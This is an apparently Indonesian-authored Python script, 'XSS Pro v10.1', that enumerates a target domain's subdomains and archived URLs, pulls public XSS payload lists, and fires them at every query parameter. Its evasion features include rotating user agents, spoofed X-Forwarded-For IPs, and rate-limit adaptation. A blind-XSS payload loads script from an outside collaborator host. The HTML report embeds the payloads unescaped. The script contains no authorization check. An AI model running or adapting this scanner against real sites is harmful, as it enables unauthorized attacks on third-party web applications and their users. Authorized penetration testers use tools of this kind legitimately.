#!/usr/bin/env python3
"""
XSS Pro v10.1 - All Parameters Edition
Dev: Bima Balance | Team: Ikan Julung Julung
Fitur: test SEMUA parameter, DOM-based, Blind XSS, Proxy, Adaptive rate limit, HTML report.
"""
import subprocess
import requests
import threading
import time
import re
import json
import random
import sys
import os
import socket
import hashlib
from urllib.parse import urlparse, parse_qs, urlencode, quote, unquote, urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import defaultdict, deque
from requests.adapters import HTTPAdapter
from requests.packages.urllib3.exceptions import InsecureRequestWarning
try:
    from tqdm import tqdm
    HAS_TQDM = True
except:
    HAS_TQDM = False
import urllib3
urllib3.disable_warnings(InsecureRequestWarning)

# ========== KONFIG ==========
THREADS = 50
TIMEOUT = 10
MAX_RETRY = 3
VERBOSE = True
REPORT_HTML = "xss_report.html"
REPORT_JSON = "xss_report.json"
REPORT_CSV = "xss_report.csv"
REPORT_TXT = "xss_report.txt"
LOG_FILE = "xss_debug.log"
PROXY = None
COLLABORATOR = "http://your-collaborator.com"
HEADERS_BASE = {
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Cache-Control": "no-cache"
}
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; rv:109.0) Gecko/20100101 Firefox/115.0"
]
PAYLOAD_SOURCES = [
    "https://raw.githubusercontent.com/payloadbox/xss-payload-list/master/Intruder/xss-payload-list.txt",
    "https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/XSS%20Injection/Intruder/xss.txt",
    "https://raw.githubusercontent.com/ismailtasdelen/xss-payload-list/master/xss-payload-list.txt",
    "https://raw.githubusercontent.com/random-robbie/xss-payloads/main/xss-payloads.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/XSS/XSS-Brute-Force.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/XSS/XSS-JS.txt",
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/XSS/XSS-Markdown.txt",
    "https://raw.githubusercontent.com/0xsobky/HackVault/main/XSS-Payloads/xss-payloads.txt",
    "https://raw.githubusercontent.com/EdOverflow/bugbounty-cheatsheet/master/cheatsheets/xss.md",
    "https://raw.githubusercontent.com/OWASP/CheatSheetSeries/master/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.md",
    "https://raw.githubusercontent.com/portswigger/portswigger-websecurity-academy/main/XSS/cheat-sheet.txt",
    "https://raw.githubusercontent.com/hackerone/hackerone-wordlists/main/XSS.txt",
    "https://raw.githubusercontent.com/cujanovic/HTML5-STRINGS/master/HTML5-STRINGS.txt"
]
# ==================================

def log(msg, level="INFO"):
    if VERBOSE:
        print(f"[{time.strftime('%H:%M:%S')}] [{level}] {msg}")
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"[{time.ctime()}] [{level}] {msg}\n")

class AdaptiveRateLimiter:
    def __init__(self, initial_delay=0.1, max_delay=5.0):
        self.delay = initial_delay
        self.max_delay = max_delay
        self.success_count = 0
        self.failure_count = 0
        self.lock = threading.Lock()
    def update(self, success):
        with self.lock:
            if success:
                self.success_count += 1
                if self.success_count > 10 and self.delay > 0.05:
                    self.delay = max(0.05, self.delay - 0.02)
                    self.success_count = 0
            else:
                self.failure_count += 1
                if self.failure_count > 3:
                    self.delay = min(self.max_delay, self.delay * 1.5)
                    self.failure_count = 0
    def wait(self):
        time.sleep(self.delay + random.uniform(-0.02, 0.05))

class CircuitBreaker:
    def __init__(self, failure_threshold=3, reset_timeout=20):
        self.failure_threshold = failure_threshold
        self.reset_timeout = reset_timeout
        self.failures = defaultdict(int)
        self.last_failure = defaultdict(float)
    def allow(self, key):
        if key in self.failures and self.failures[key] >= self.failure_threshold:
            if time.time() - self.last_failure[key] > self.reset_timeout:
                self.failures[key] = 0
                return True
            return False
        return True
    def record_failure(self, key):
        self.failures[key] += 1
        self.last_failure[key] = time.time()
    def record_success(self, key):
        self.failures[key] = max(0, self.failures[key] - 1)

def get_session(cb, rate_limiter):
    s = requests.Session()
    s.verify = False
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    adapter = HTTPAdapter(pool_connections=50, pool_maxsize=50)
    s.mount('http://', adapter)
    s.mount('https://', adapter)
    orig = s.request
    def req(method, url, **kwargs):
        key = urlparse(url).netloc
        if not cb.allow(key):
            raise Exception(f"Circuit open {key}")
        for attempt in range(MAX_RETRY+1):
            try:
                rate_limiter.wait()
                resp = orig(method, url, timeout=TIMEOUT, **kwargs)
                if resp.status_code in [429, 503] and attempt < MAX_RETRY:
                    cb.record_failure(key)
                    wait = (2 ** attempt) + random.uniform(0, 1)
                    log(f"Rate limited {key}, waiting {wait:.2f}s", "WARN")
                    time.sleep(wait)
                    rate_limiter.update(False)
                    continue
                if resp.status_code in [500, 502, 504] and attempt < MAX_RETRY:
                    cb.record_failure(key)
                    time.sleep(0.5 * (2 ** attempt))
                    continue
                cb.record_success(key)
                rate_limiter.update(True)
                return resp
            except (requests.exceptions.ConnectionError, requests.exceptions.Timeout, requests.exceptions.SSLError) as e:
                if attempt < MAX_RETRY:
                    cb.record_failure(key)
                    time.sleep(0.5 * (2 ** attempt))
                    continue
                else:
                    raise
            except Exception as e:
                raise
        raise requests.exceptions.RetryError("Max retries")
    s.request = req
    return s

def fetch_payloads():
    all_p = set()
    for src in PAYLOAD_SOURCES:
        try:
            resp = requests.get(src, timeout=20, proxies={"http": PROXY, "https": PROXY} if PROXY else None)
            if resp.status_code == 200:
                lines = resp.text.splitlines()
                for line in lines:
                    line = line.strip()
                    if not line or line.startswith('#') or line.startswith('//'):
                        continue
                    if src.endswith('.md'):
                        if '<' in line and '>' in line:
                            all_p.add(line)
                        backtick_match = re.search(r'`([^`]+)`', line)
                        if backtick_match:
                            all_p.add(backtick_match.group(1))
                        if any(c in line for c in ['<', '>', '"', "'", '(', ')', '{', '}', ';', '=']):
                            all_p.add(line)
                        continue
                    if any(c in line for c in ['<', '>', '"', "'", '(', ')', '{', '}', ';', '=']):
                        all_p.add(line)
                    elif len(line) > 2:
                        all_p.add(line)
                log(f"ambil {len(lines)} baris dari {src}, total payload terkumpul: {len(all_p)}")
        except Exception as e:
            log(f"gagal fetch {src}: {e}", "WARN")
    if not all_p:
        all_p = {"<script>alert(1)</script>","<img src=x onerror=alert(1)>","<svg/onload=alert(1)>"}
    log(f"TOTAL PAYLOAD AKHIR: {len(all_p)}")
    return list(all_p)

def get_subdomains(domain):
    log(f"subfinder scanning {domain}...")
    try:
        proc = subprocess.run(["subfinder", "-d", domain, "-silent"], capture_output=True, text=True, timeout=60, check=False)
        if proc.returncode == 0:
            subs = [s.strip() for s in proc.stdout.splitlines() if s.strip()]
            log(f"ditemukan {len(subs)} subdomain")
            return subs
    except:
        pass
    return [domain]

def stream_crawl_and_test(domain, session, payloads, results, lock, progress):
    urls = set()
    try:
        proc = subprocess.Popen(["gau", "--subs", domain], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
        for line in iter(proc.stdout.readline, ''):
            u = line.strip()
            if u and u.startswith('http'):
                urls.add(u)
                test_url_realtime(u, session, payloads, results, lock, progress)
        proc.terminate()
    except:
        pass
    try:
        resp = session.request("GET", f"https://web.archive.org/cdx/search/cdx?url=*.{domain}/*&output=json&fl=original&collapse=urlkey&limit=5000", timeout=20)
        if resp.status_code == 200:
            data = resp.json()
            if len(data) > 1:
                for row in data[1:]:
                    if row:
                        u = row[0]
                        if u and u not in urls:
                            urls.add(u)
                            test_url_realtime(u, session, payloads, results, lock, progress)
    except:
        pass
    log(f"total url unik dari {domain}: {len(urls)}")

def test_url_realtime(url, session, payloads, results, lock, progress):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    params = list(qs.keys())  # AMBIL SEMUA PARAMETER
    
    if not params:
        if progress: progress.update(1)
        return
    
    for param in params:
        random.shuffle(payloads)
        for payload in payloads[:15]:
            # reflected XSS
            success, vuln_url, snippet = test_payload_fast(url, param, payload, session)
            if success:
                with lock:
                    results.append({"url": vuln_url, "param": param, "payload": payload, "snippet": snippet, "type": "reflected"})
                    log(f"!! REFLECTED XSS: {vuln_url} (param={param})", "VULN")
                    if progress: progress.update(1)
                return
            # DOM-based XSS
            dom_success, dom_url, dom_snippet = test_dom_xss(url, param, payload, session)
            if dom_success:
                with lock:
                    results.append({"url": dom_url, "param": param, "payload": payload, "snippet": dom_snippet, "type": "dom"})
                    log(f"!! DOM XSS: {dom_url} (param={param})", "VULN")
                    if progress: progress.update(1)
                return
            # Blind XSS
            blind_payload = f"<script src={COLLABORATOR}/xss_{hashlib.md5(url.encode()).hexdigest()[:8]}.js></script>"
            blind_success, blind_url, blind_snippet = test_payload_fast(url, param, blind_payload, session)
            if blind_success:
                with lock:
                    results.append({"url": blind_url, "param": param, "payload": blind_payload, "snippet": blind_snippet, "type": "blind"})
                    log(f"!! BLIND XSS: {blind_url} (param={param})", "VULN")
                    if progress: progress.update(1)
                return
    if progress: progress.update(1)

def test_payload_fast(url, param, payload, session):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    if param not in qs:
        return False, None, None
    headers = HEADERS_BASE.copy()
    headers["User-Agent"] = random.choice(USER_AGENTS)
    headers["X-Forwarded-For"] = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"
    headers["X-Real-IP"] = headers["X-Forwarded-For"]
    headers["Referer"] = f"https://{parsed.netloc}/"
    qs_copy = qs.copy()
    qs_copy[param] = [payload]
    new_query = urlencode(qs_copy, doseq=True)
    test_url = parsed._replace(query=new_query).geturl()
    try:
        resp = session.request('GET', test_url, headers=headers)
        text = resp.text
        if payload in text or quote(payload) in text or unquote(payload) in text:
            return True, test_url, text[:200]
        if re.search(r'(value|content|innerHTML|textContent)\s*=\s*["\']?.*?' + re.escape(payload[:20]), text, re.I):
            return True, test_url, text[:200]
        if re.search(r'<script>.*?' + re.escape(payload[:30]) + '.*?</script>', text, re.I | re.S):
            return True, test_url, text[:200]
    except:
        pass
    return False, None, None

def test_dom_xss(url, param, payload, session):
    """Test DOM-based XSS dengan scanning JS response."""
    parsed = urlparse(url)
    qs = parse_qs(parsed.query)
    if param not in qs:
        return False, None, None
    headers = HEADERS_BASE.copy()
    headers["User-Agent"] = random.choice(USER_AGENTS)
    qs_copy = qs.copy()
    qs_copy[param] = [payload]
    new_query = urlencode(qs_copy, doseq=True)
    test_url = parsed._replace(query=new_query).geturl()
    try:
        resp = session.request('GET', test_url, headers=headers)
        text = resp.text
        js_patterns = [
            r'document\.write\s*\(\s*["\']([^"\']*)["\']\s*\)',
            r'document\.writeln\s*\(\s*["\']([^"\']*)["\']\s*\)',
            r'eval\s*\(\s*["\']([^"\']*)["\']\s*\)',
            r'innerHTML\s*=\s*["\']([^"\']*)["\']',
            r'outerHTML\s*=\s*["\']([^"\']*)["\']',
            r'setTimeout\s*\(\s*["\']([^"\']*)["\']',
            r'setInterval\s*\(\s*["\']([^"\']*)["\']',
        ]
        for pattern in js_patterns:
            matches = re.findall(pattern, text, re.I | re.S)
            for match in matches:
                if payload in match or quote(payload) in match:
                    return True, test_url, f"DOM sink found: {match[:100]}"
        event_patterns = [
            r'onerror\s*=\s*["\']([^"\']*)["\']',
            r'onload\s*=\s*["\']([^"\']*)["\']',
            r'onclick\s*=\s*["\']([^"\']*)["\']',
            r'onmouseover\s*=\s*["\']([^"\']*)["\']',
        ]
        for pattern in event_patterns:
            matches = re.findall(pattern, text, re.I)
            for match in matches:
                if payload in match or quote(payload) in match:
                    return True, test_url, f"Event handler: {match[:100]}"
    except:
        pass
    return False, None, None

def generate_html_report(results, domain):
    html = f"""<!DOCTYPE html>
<html>
<head>
    <title>XSS Report - {domain}</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 20px; background: #0d1117; color: #c9d1d9; }}
        h1 {{ color: #58a6ff; }}
        .vuln {{ background: #161b22; border: 1px solid #30363d; border-radius: 8px; padding: 15px; margin: 10px 0; }}
        .type {{ display: inline-block; padding: 2px 10px; border-radius: 12px; font-size: 12px; font-weight: bold; }}
        .reflected {{ background: #d73a49; color: white; }}
        .dom {{ background: #f0883e; color: white; }}
        .blind {{ background: #58a6ff; color: white; }}
        .url {{ color: #58a6ff; word-break: break-all; }}
        .payload {{ background: #0d1117; padding: 8px; border: 1px solid #30363d; border-radius: 4px; font-family: monospace; overflow-x: auto; }}
        .snippet {{ background: #0d1117; padding: 8px; border: 1px solid #30363d; border-radius: 4px; font-family: monospace; font-size: 12px; max-height: 200px; overflow: auto; }}
        .meta {{ color: #8b949e; font-size: 14px; }}
        .badge {{ background: #d73a49; color: white; padding: 2px 8px; border-radius: 12px; font-size: 12px; }}
    </style>
</head>
<body>
    <h1>🔒 XSS Vulnerability Report</h1>
    <p><strong>Target:</strong> {domain}</p>
    <p><strong>Generated:</strong> {time.ctime()}</p>
    <p><strong>Total Findings:</strong> {len(results)}</p>
    <hr>
"""
    for r in results:
        html += f"""
    <div class="vuln">
        <div>
            <span class="type {r.get('type','reflected')}">{r.get('type','reflected').upper()}</span>
            <span class="badge">XSS</span>
        </div>
        <p><strong>URL:</strong> <span class="url">{r.get('url','')}</span></p>
        <p><strong>Parameter:</strong> {r.get('param','')}</p>
        <p><strong>Payload:</strong></p>
        <div class="payload">{r.get('payload','')}</div>
        <p><strong>Response Snippet:</strong></p>
        <div class="snippet">{r.get('snippet','')}</div>
        <p class="meta">Found at {time.ctime()}</p>
    </div>
"""
    html += """
</body>
</html>
"""
    return html

def main():
    global PROXY, COLLABORATOR
    log("=== XSS Pro v10.1 - All Parameters Edition ===")
    log("Dev: Bima Balance | Team: Ikan Julung Julung")
    
    domain = input("Domain target: ").strip()
    if not domain:
        log("Domain kosong!", "ERROR")
        return
    
    proxy_input = input("Proxy (opsional, format http://127.0.0.1:8080): ").strip()
    if proxy_input:
        PROXY = proxy_input
    
    collab_input = input("Collaborator URL (opsional, untuk blind XSS): ").strip()
    if collab_input:
        COLLABORATOR = collab_input
    
    auth_input = input("Header auth (opsional, key:value): ").strip()
    auth_headers = {}
    if auth_input:
        try:
            k, v = auth_input.split(':',1)
            auth_headers[k.strip()] = v.strip()
        except:
            log("Format header salah, skip", "WARN")
    HEADERS_BASE.update(auth_headers)

    rate_limiter = AdaptiveRateLimiter()
    cb = CircuitBreaker()
    session = get_session(cb, rate_limiter)
    payloads = fetch_payloads()
    log(f"Total payload: {len(payloads)}")

    subs = get_subdomains(domain)
    if not subs: subs = [domain]
    log(f"Subdomain: {len(subs)}")

    results = []
    lock = threading.Lock()
    total_estimate = len(subs) * 500
    pbar = tqdm(total=total_estimate, desc="Stream XSS", unit="url") if HAS_TQDM else None

    with ThreadPoolExecutor(max_workers=min(len(subs), 20)) as ex:
        futures = {ex.submit(stream_crawl_and_test, sub, session, payloads, results, lock, pbar): sub for sub in subs}
        for f in as_completed(futures):
            try:
                f.result(timeout=60)
            except Exception as e:
                log(f"thread error: {e}", "ERROR")
    if pbar: pbar.close()

    log(f"Selesai, total XSS: {len(results)}")
    
    with open(REPORT_JSON, "w") as f:
        json.dump({"target":domain,"time":time.ctime(),"findings":results}, f, indent=2)
    
    import csv
    with open(REPORT_CSV, "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(["url","parameter","payload","type"])
        for r in results:
            w.writerow([r.get('url',''), r.get('param',''), r.get('payload',''), r.get('type','reflected')])
    
    with open(REPORT_TXT, "w") as f:
        f.write("========== XSS PRO V10.1 REPORT ==========\n")
        f.write(f"Target: {domain}\nWaktu: {time.ctime()}\nTemuan: {len(results)}\n")
        for r in results:
            f.write(f"URL: {r.get('url')}\nParam: {r.get('param')}\nPayload: {r.get('payload')}\nType: {r.get('type','reflected')}\n")
            f.write("-"*40+"\n")
    
    with open(REPORT_HTML, "w") as f:
        f.write(generate_html_report(results, domain))
    
    log(f"Report: {REPORT_JSON}, {REPORT_CSV}, {REPORT_TXT}, {REPORT_HTML}")
    
    if results:
        for r in results:
            log(f"VULN: {r['url']} (param: {r['param']}, type: {r.get('type','reflected')})", "VULN")
    else:
        log("Tidak ada XSS ditemukan", "INFO")

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: log("Dibatalkan user", "WARN"); sys.exit(0)
    except Exception as e: log(f"Fatal: {e}", "ERROR"); sys.exit(1)